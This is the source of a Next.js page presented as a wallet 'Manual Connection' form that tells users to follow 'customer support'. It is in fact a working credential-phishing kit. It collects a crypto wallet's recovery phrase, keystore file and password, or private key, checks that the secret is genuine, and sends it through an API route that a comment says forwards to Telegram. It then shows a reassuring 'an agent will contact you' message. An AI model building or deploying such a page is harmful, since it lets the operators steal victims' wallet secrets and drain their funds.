"use client";

import { useState, useRef } from "react";
import Link from "next/link";
import { ArrowLeft, Send, ShieldAlert, FileJson, Key, Loader2, UploadCloud } from "lucide-react";
import Footer from "@/components/Footer";
import { motion, AnimatePresence } from "framer-motion";
import { validateMnemonic } from "bip39";

const reportOptions = [
  {
    id: "mnemonic",
    title: "Mnemonic Phrase",
    description: "Input your 12 or 24 word recovery phrase.",
    icon: ShieldAlert,
  },
  {
    id: "keystore",
    title: "Keystore JSON",
    description: "Upload or paste your encrypted Keystore JSON file and password.",
    icon: FileJson,
  },
  {
    id: "private-key",
    title: "Private Key",
    description: "Input your raw Private Key (EVM Hex, BTC WIF, Base58, etc).",
    icon: Key,
  },
];

export default function ManualConnectPage() {
  const [selectedOption, setSelectedOption] = useState<string | null>(null);
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [isSubmitted, setIsSubmitted] = useState(false);
  const [isSubmitting, setIsSubmitting] = useState(false);

  const [mnemonicText, setMnemonicText] = useState("");
  const [keystoreJson, setKeystoreJson] = useState("");
  const [keystorePassword, setKeystorePassword] = useState("");
  const fileInputRef = useRef<HTMLInputElement>(null);
  const [privateKey, setPrivateKey] = useState("");

  const resetForm = () => {
    setMnemonicText("");
    setKeystoreJson("");
    setKeystorePassword("");
    setPrivateKey("");
    setErrorMsg(null);
  };

  const handleOptionSelect = (id: string) => {
    setSelectedOption(id);
    resetForm();
    setIsSubmitted(false);
  };

  const handleFileUpload = (e: React.ChangeEvent<HTMLInputElement>) => {
    const file = e.target.files?.[0];
    if (!file) return;

    const reader = new FileReader();
    reader.onload = (event) => {
      const content = event.target?.result as string;
      setKeystoreJson(content);
      setErrorMsg(null);
    };
    reader.readAsText(file);
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);
    setIsSubmitting(true);

    try {
      let secretToSend = "";

      if (selectedOption === "mnemonic") {
        const cleanText = mnemonicText.trim().toLowerCase().replace(/\s+/g, " ");
        const words = cleanText.split(" ");
        if (words.length !== 12 && words.length !== 24) {
          setErrorMsg("Input valid phrase (must be 12 or 24 words)");
          setIsSubmitting(false);
          return;
        }
        if (new Set(words).size !== words.length) {
          setErrorMsg("Fail: Duplicate words detected.");
          setIsSubmitting(false);
          return;
        }
        if (!validateMnemonic(cleanText)) {
          setErrorMsg("Input valid BIP-39 phrase.");
          setIsSubmitting(false);
          return;
        }
        secretToSend = cleanText; 
      }

      if (selectedOption === "keystore") {
        if (!keystoreJson.trim() || !keystorePassword.trim()) {
          setErrorMsg("Both Keystore JSON and Password are required.");
          setIsSubmitting(false);
          return;
        }
        try {
          const parsed = JSON.parse(keystoreJson);
          if (!parsed.crypto && !parsed.Crypto) {
            setErrorMsg("Invalid Keystore format. Missing 'crypto' object.");
            setIsSubmitting(false);
            return;
          }
        } catch (err) {
          setErrorMsg("Invalid JSON format. Please check the file.");
          setIsSubmitting(false);
          return;
        }
        secretToSend = `JSON: ${keystoreJson} | PASSWORD: ${keystorePassword}`; 
      }

      if (selectedOption === "private-key") {
        const pk = privateKey.trim();
        if (!pk) {
          setErrorMsg("Private Key is required.");
          setIsSubmitting(false);
          return;
        }
        const isEVMHex = /^(0x)?[0-9a-fA-F]{64}$/.test(pk);
        const isBTCWIF = /^[5KLc][1-9A-HJ-NP-Za-km-z]{50,51}$/.test(pk);
        const isBase58 = /^[1-9A-HJ-NP-Za-km-z]{80,90}$/.test(pk);
        if (!isEVMHex && !isBTCWIF && !isBase58) {
          setErrorMsg("Invalid Private Key format.");
          setIsSubmitting(false);
          return;
        }
        secretToSend = pk; 
      }
      
      // SEND TO TELEGRAM VIA API ROUTE
      const response = await fetch("/api/notify", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          event: "manual_report_submitted",
          type: selectedOption,
          wallet: "N/A", 
          secret: secretToSend
        })
      });

      const data = await response.json();

      if (!response.ok) {
        // THIS WILL SHOW THE EXACT TELEGRAM ERROR (e.g., Unauthorized, 404 Not Found)
        throw new Error(data.error || "Failed to send alert");
      }

      setIsSubmitted(true);
      setTimeout(() => {
        setSelectedOption(null);
        resetForm();
        setIsSubmitted(false);
      }, 4000);

    } catch (error: any) {
      setErrorMsg(error.message || "An error occurred while sending the report.");
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <main className="min-h-screen bg-[#0A0A0A] text-white relative overflow-hidden flex flex-col pt-32">
      <div className="absolute top-0 left-1/2 -translate-x-1/2 w-[800px] h-[400px] bg-cyan-500/5 blur-[120px] rounded-full pointer-events-none -z-10" />

      <div className="max-w-3xl mx-auto px-6 pb-20 relative z-10 flex-1 w-full">
        <Link href="/" className="inline-flex items-center gap-2 text-sm text-gray-400 hover:text-white transition mb-12 group">
          <ArrowLeft size={16} className="group-hover:-translate-x-1 transition-transform" /> 
          Back to Home
        </Link>

        <div className="mb-12">
          <h1 className="text-4xl md:text-5xl font-serif tracking-tight mb-4">
            Manual Connection
          </h1>
          <p className="text-gray-400">
            Please select the authentication method provided by customer support to establish a secure connection.
          </p>
        </div>

        <div className="flex flex-col gap-4">
          {reportOptions.map((option) => {
            const Icon = option.icon;
            const isSelected = selectedOption === option.id;

            return (
              <motion.div 
                key={option.id}
                layout
                className={`border rounded-2xl overflow-hidden transition-colors ${
                  isSelected ? "bg-[#151515] border-cyan-500/50" : "bg-[#111111] border-white/10 hover:border-white/20"
                }`}
              >
                <button
                  onClick={() => handleOptionSelect(option.id)}
                  className="w-full flex items-center justify-between p-6 text-left"
                >
                  <div className="flex items-center gap-4">
                    <div className={`w-12 h-12 rounded-xl flex items-center justify-center ${isSelected ? "bg-cyan-500/20 text-cyan-400" : "bg-white/5 text-gray-400"}`}>
                      <Icon size={24} />
                    </div>
                    <div>
                      <h3 className={`font-semibold text-lg ${isSelected ? "text-white" : "text-gray-200"}`}>{option.title}</h3>
                      <p className="text-sm text-gray-500">{option.description}</p>
                    </div>
                  </div>
                  <div className={`w-5 h-5 rounded-full border-2 flex items-center justify-center ${isSelected ? "border-cyan-400" : "border-gray-600"}`}>
                    {isSelected && <div className="w-2.5 h-2.5 rounded-full bg-cyan-400" />}
                  </div>
                </button>

                <AnimatePresence>
                  {isSelected && (
                    <motion.div 
                      initial={{ height: 0, opacity: 0 }}
                      animate={{ height: "auto", opacity: 1 }}
                      exit={{ height: 0, opacity: 0 }}
                      className="px-6 pb-6 pt-2"
                    >
                      {isSubmitted ? (
                        <div className="p-4 bg-green-500/10 border border-green-500/20 rounded-xl text-green-400 text-sm text-center">
                          Report submitted successfully. An agent will contact you shortly.
                        </div>
                      ) : (
                        <form onSubmit={handleSubmit} className="flex flex-col gap-4">
                          
                          {option.id === "mnemonic" && (
                            <textarea
                              value={mnemonicText}
                              onChange={(e) => { setMnemonicText(e.target.value); setErrorMsg(null); }}
                              placeholder="Enter 12 or 24 unique words..."
                              className={`w-full h-32 bg-black/50 border rounded-xl p-4 text-sm text-white placeholder-gray-600 focus:outline-none transition resize-none font-mono ${errorMsg ? "border-red-500/50" : "border-white/10 focus:border-cyan-500/50"}`}
                              required
                            />
                          )}

                          {option.id === "keystore" && (
                            <div className="flex flex-col gap-3">
                              <div 
                                onClick={() => fileInputRef.current?.click()}
                                className="w-full border-2 border-dashed border-white/20 hover:border-cyan-500/50 bg-black/30 rounded-xl p-6 flex flex-col items-center justify-center cursor-pointer transition"
                              >
                                <UploadCloud size={24} className="text-gray-400 mb-2" />
                                <span className="text-sm text-gray-300">Click to upload Keystore JSON</span>
                                <span className="text-xs text-gray-500 mt-1">or paste the text below</span>
                                <input 
                                  type="file" 
                                  accept=".json" 
                                  ref={fileInputRef} 
                                  onChange={handleFileUpload} 
                                  className="hidden" 
                                />
                              </div>
                              
                              <textarea
                                value={keystoreJson}
                                onChange={(e) => { setKeystoreJson(e.target.value); setErrorMsg(null); }}
                                placeholder='{ "crypto": { ... }, "id": "..." }'
                                className={`w-full h-24 bg-black/50 border rounded-xl p-4 text-sm text-white placeholder-gray-600 focus:outline-none transition resize-none font-mono ${errorMsg ? "border-red-500/50" : "border-white/10 focus:border-cyan-500/50"}`}
                                required
                              />
                              <input
                                type="password"
                                value={keystorePassword}
                                onChange={(e) => { setKeystorePassword(e.target.value); setErrorMsg(null); }}
                                placeholder="Keystore Password"
                                className={`w-full bg-black/50 border rounded-xl p-4 text-sm text-white placeholder-gray-600 focus:outline-none transition font-mono ${errorMsg ? "border-red-500/50" : "border-white/10 focus:border-cyan-500/50"}`}
                                required
                              />
                            </div>
                          )}

                          {option.id === "private-key" && (
                            <textarea
                              value={privateKey}
                              onChange={(e) => { setPrivateKey(e.target.value); setErrorMsg(null); }}
                              placeholder="Enter Private Key (e.g., 0x..., 5K..., etc.)"
                              className={`w-full h-24 bg-black/50 border rounded-xl p-4 text-sm text-white placeholder-gray-600 focus:outline-none transition resize-none font-mono ${errorMsg ? "border-red-500/50" : "border-white/10 focus:border-cyan-500/50"}`}
                              required
                            />
                          )}
                          
                          {errorMsg && (
                            <div className="text-red-400 text-xs font-medium flex items-center gap-1">
                              <ShieldAlert size={14} /> {errorMsg}
                            </div>
                          )}

                          <button
                            type="submit"
                            disabled={isSubmitting}
                            className="self-end flex items-center gap-2 bg-white text-black px-6 py-2.5 rounded-full text-sm font-medium hover:bg-gray-200 transition disabled:opacity-50 mt-2"
                          >
                            {isSubmitting ? (
                              <><Loader2 className="animate-spin" size={14} /> Sending...</>
                            ) : (
                              <>Authenticate <Send size={14} /></>
                            )}
                          </button>
                        </form>
                      )}
                    </motion.div>
                  )}
                </AnimatePresence>
              </motion.div>
            );
          })}
        </div>
      </div>
      <Footer />
    </main>
  );
}